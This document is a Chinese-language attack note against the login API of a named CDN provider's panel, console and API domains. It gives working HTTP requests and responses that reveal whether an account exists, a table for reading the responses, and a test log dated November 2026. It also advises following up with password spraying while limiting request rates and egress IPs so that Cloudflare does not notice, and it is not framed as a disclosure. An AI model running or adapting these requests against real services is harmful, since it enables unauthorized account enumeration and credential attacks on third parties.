# 极星云 / pineapplecdn CDN 面板 登录账号枚举

## 前置条件
- 目标：panel.polestarcloud.com / console.polestarcloud.com / api.polestarcloud.com（三域名共用账号库）
- HTTPS 443 可达（前置 Cloudflare）
- 无需任何 Cookie / Authorization / 凭据
- 需要 JSON 通道，字段名固定为 `loginId` / `loginPwd`

## 判定请求

### 1) 账号存在（进入密码校验分支）
```
POST /api/auth/login HTTP/2
Host: panel.polestarcloud.com
Content-Type: application/json

{"loginId":"admin","loginPwd":"admin"}
```
响应：
```
HTTP/2 200
{"msg":"Email and password does not match, please enter again","code":403}
```

### 2) 账号不存在（差分文案）
```
POST /api/auth/login HTTP/2
Host: panel.polestarcloud.com
Content-Type: application/json

{"loginId":"nosuchuser_zzz@example.com","loginPwd":"admin"}
```
响应：
```
HTTP/2 200
{"msg":"Email does not exist, please enter again","code":403}
```

### 3) 通道自检（确认不是通用拦截）
```
POST /api/auth/login HTTP/2
Host: panel.polestarcloud.com
Content-Type: application/json

{}
```
响应：
```
HTTP/2 200
{"msg":"loginForm.loginId is required and cannot be blank, please enter again;loginForm.loginPwd is required and cannot be blank, please enter again","code":400}
```
`code:400` + 业务字段名说明请求确实进入了业务校验，字段名与 JSON 通道正确。

### 4) 跨域名复用（console 共用账号库）
```
POST /api/auth/login HTTP/2
Host: console.polestarcloud.com
Content-Type: application/json

{"loginId":"admin","loginPwd":"admin"}
```
响应：
```
HTTP/2 200
{"msg":"Email and password does not match, please enter again","code":403}
```
说明：console 前端 JS 里 loginPwd 走 forge RSA-OAEP 加密，但服务端同时接受明文，复用时不必实现加密。
控制台前端 bundle 中可 grep 到登录相关字段与 `Cf-Token` / `cf-token` 头，但本次三条请求均未带该头仍可正常进入业务校验。

## 判据表
| 响应 msg | 含义 |
|---|---|
| `Email and password does not match, please enter again` | 账号存在（密码错） |
| `Email does not exist, please enter again` | 账号不存在 |
| `loginForm.loginId is required ...` (code 400) | 字段名/通道错误，或请求未进入业务层 |

两种情况 HTTP 状态码与 code 均为 403，**必须按 msg 文案判别**，不能只看状态码/错误码。

## 反制与注意事项
- 登录入口无验证码 / 滑块 / geetest / 二次验证前置，枚举后可直连口令喷洒；控制频率与出口 IP，避免触发 Cloudflare 风控。
- 本机若配置了 HTTP 代理，可能拿到代理页造成假 200/假命中，curl 加 `--noproxy '*'` 或直连。
- 只有 admin 这类默认账号是已知常量；其余账号名需自备候选字典（企业邮箱域名、子域管理员命名习惯）。
- 若目标版本更新后两分支文案归一，该 oracle 即失效。

## 实测记录（2026-11-08 09:31–09:36 UTC）
- panel：loginId=admin → `does not match`；不存在的邮箱 → `does not exist`；空 body → code 400 必填提示。
- console：loginId=admin 明文提交 → `does not match`（与 panel 共用账号库）。
- 全程无验证码挑战。